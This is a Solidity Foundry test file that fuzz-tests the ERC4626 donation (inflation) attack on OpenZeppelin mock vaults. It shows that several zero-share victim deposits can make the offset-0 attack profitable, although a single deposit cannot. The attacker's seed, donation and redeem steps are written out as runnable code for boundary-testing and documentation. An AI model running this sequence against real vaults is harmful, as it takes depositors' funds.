// SPDX-License-Identifier: MIT

pragma solidity ^0.8.31;

import {Test} from "forge-std/Test.sol";

import {ERC20} from "@openzeppelin/contracts/token/ERC20/ERC20.sol";
import {ERC4626} from "@openzeppelin/contracts/token/ERC20/extensions/ERC4626.sol";

import {ERC20Mock} from "@openzeppelin/contracts/mocks/token/ERC20Mock.sol";
import {ERC4626Mock} from "@openzeppelin/contracts/mocks/token/ERC4626Mock.sol";
import {ERC4626OffsetMock} from "@openzeppelin/contracts/mocks/token/ERC4626OffsetMock.sol";

contract ERC4626BoundaryOffsetMock is ERC4626OffsetMock {
    constructor(ERC20 underlying_, uint8 offset_)
        ERC20("My Token Vault", "MTKNV")
        ERC4626(underlying_)
        ERC4626OffsetMock(offset_)
    {}
}

/**
 * @dev Boundary tests for the donation (inflation) attack against the virtual
 * shares/assets offset, in the sequence case the guide does not derive.
 *
 * The guide ("Defending with a virtual offset") bounds a single user deposit
 * `u`: with offset 0 the attacker's loss is at least `u`. That bound does not
 * compose over a sequence. A deposit that mints zero shares only raises
 * `totalAssets`, so the zero-share ceiling for the next deposit rises while
 * the attacker's cost stays fixed, and captured value accumulates against a
 * fixed loss.
 *
 * With offset 0, a 1 wei seed deposit (1 share) and a donation `D`, capturing
 * a total of `U` through zero-share deposits lets the attacker redeem
 * `floor((D + U + 2) / 2)` against a cost of `1 + D`. The attack breaks even
 * at `U = D` and `U = D + 1`, and is profitable exactly from `U = D + 2`.
 *
 * This pins a documentation boundary, not a new exposure: every captured
 * deposit has `previewDeposit(u) == 0`, and the existing caution to verify
 * the amount received (or deposit through a router that does) already covers
 * users who check. The point is that "non-profitable even if an attacker is
 * able to capture value from multiple user deposits" holds per deposit, not
 * for the accumulated total.
 */
contract ERC4626InflationBoundaryTest is Test {
    address private _attacker = makeAddr("attacker");
    address[3] private _victims = [makeAddr("victim1"), makeAddr("victim2"), makeAddr("victim3")];

    function _deploy(uint8 offset) private returns (ERC20Mock token, ERC4626 vault) {
        token = new ERC20Mock();
        vault = offset == 0
            ? ERC4626(address(new ERC4626Mock(address(token))))
            : ERC4626(address(new ERC4626BoundaryOffsetMock(token, offset)));
    }

    function _fund(ERC20Mock token, ERC4626 vault, address account, uint256 amount) private {
        token.mint(account, amount);
        vm.prank(account);
        token.approve(address(vault), amount);
    }

    /// @dev Attacker seeds 1 wei and donates `donation` directly to the vault.
    function _seedAndDonate(ERC20Mock token, ERC4626 vault, uint256 donation) private {
        _fund(token, vault, _attacker, 1 + donation);
        vm.startPrank(_attacker);
        vault.deposit(1, _attacker);
        token.transfer(address(vault), donation);
        vm.stopPrank();
    }

    /**
     * @dev Capture exactly `total` through deposits that each mint zero
     * shares, taking the largest zero-share chunk available at each step and
     * rotating over distinct depositors. Asserts the zero-share condition on
     * every step, then returns what the attacker redeems for their 1 share.
     */
    function _captureZeroShareTotal(ERC20Mock token, ERC4626 vault, uint256 total) private returns (uint256) {
        uint256 remaining = total;
        uint256 step;
        while (remaining > 0) {
            // Offset 0, supply 1: `u` mints zero shares iff `2 * u < assets + 1`.
            uint256 ceiling = vault.totalAssets() / 2;
            uint256 chunk = remaining < ceiling ? remaining : ceiling;
            assertGt(chunk, 0, "zero-share ceiling must stay positive");
            assertEq(vault.previewDeposit(chunk), 0, "chunk must preview zero shares");

            address victim = _victims[step % _victims.length];
            _fund(token, vault, victim, chunk);
            vm.prank(victim);
            assertEq(vault.deposit(chunk, victim), 0, "chunk must mint zero shares");

            remaining -= chunk;
            ++step;
        }
        vm.prank(_attacker);
        return vault.redeem(1, _attacker, _attacker);
    }

    /**
     * @dev The smallest deposit that mints a share is exactly
     * `ceil((totalAssets + 1) / (totalSupply + 10 ** offset))`, in any state
     * reached by a seed deposit plus a donation.
     */
    function testFuzzZeroShareThresholdIsExact(uint8 offset, uint256 seed, uint256 donation) public {
        offset = uint8(bound(offset, 0, 2));
        seed = bound(seed, 1, 1e12);
        donation = bound(donation, 1, 1e18);

        (ERC20Mock token, ERC4626 vault) = _deploy(offset);
        _fund(token, vault, _attacker, seed + donation);
        vm.startPrank(_attacker);
        vault.deposit(seed, _attacker);
        token.transfer(address(vault), donation);
        vm.stopPrank();

        uint256 numerator = vault.totalAssets() + 1;
        uint256 denominator = vault.totalSupply() + 10 ** uint256(offset);
        uint256 threshold = (numerator + denominator - 1) / denominator;

        assertGe(vault.previewDeposit(threshold), 1, "threshold deposit must mint a share");
        if (threshold > 1) {
            assertEq(vault.previewDeposit(threshold - 1), 0, "one wei below must mint zero");
        }
    }

    /**
     * @dev Offset 0 sequence boundary: break-even at `U = D` and `U = D + 1`,
     * first profit (1 wei) at `U = D + 2`, for any donation.
     */
    function testFuzzMultipleZeroShareDepositsThreshold(uint256 donation) public {
        donation = bound(donation, 2, 1e18);
        uint256 cost = 1 + donation;

        uint256[3] memory totals = [donation, donation + 1, donation + 2];
        uint256[3] memory expected = [cost, cost, cost + 1];
        for (uint256 i = 0; i < totals.length; ++i) {
            (ERC20Mock token, ERC4626 vault) = _deploy(0);
            _seedAndDonate(token, vault, donation);
            assertEq(_captureZeroShareTotal(token, vault, totals[i]), expected[i]);
        }
    }

    /// @dev Concrete instance: donate 100, three deposits of 50 mint nothing.
    function testMultipleZeroShareDepositsConcrete() public {
        (ERC20Mock token, ERC4626 vault) = _deploy(0);
        _seedAndDonate(token, vault, 100);

        for (uint256 i = 0; i < _victims.length; ++i) {
            assertEq(vault.previewDeposit(50), 0);
            _fund(token, vault, _victims[i], 50);
            vm.prank(_victims[i]);
            assertEq(vault.deposit(50, _victims[i]), 0);
        }

        vm.prank(_attacker);
        // Cost was 101; capturing 150 in zero-share deposits returns 126.
        assertEq(vault.redeem(1, _attacker, _attacker), 126);
    }

    /**
     * @dev Contrast with the case the guide derives: a single deposit, of any
     * size, never makes the offset 0 attack profitable.
     */
    function testFuzzSingleDepositNeverProfitable(uint256 donation, uint256 deposit) public {
        donation = bound(donation, 1, 1e18);
        deposit = bound(deposit, 1, 1e24);

        (ERC20Mock token, ERC4626 vault) = _deploy(0);
        _seedAndDonate(token, vault, donation);

        _fund(token, vault, _victims[0], deposit);
        vm.prank(_victims[0]);
        vault.deposit(deposit, _victims[0]);

        vm.prank(_attacker);
        assertLe(vault.redeem(1, _attacker, _attacker), 1 + donation);
    }
}
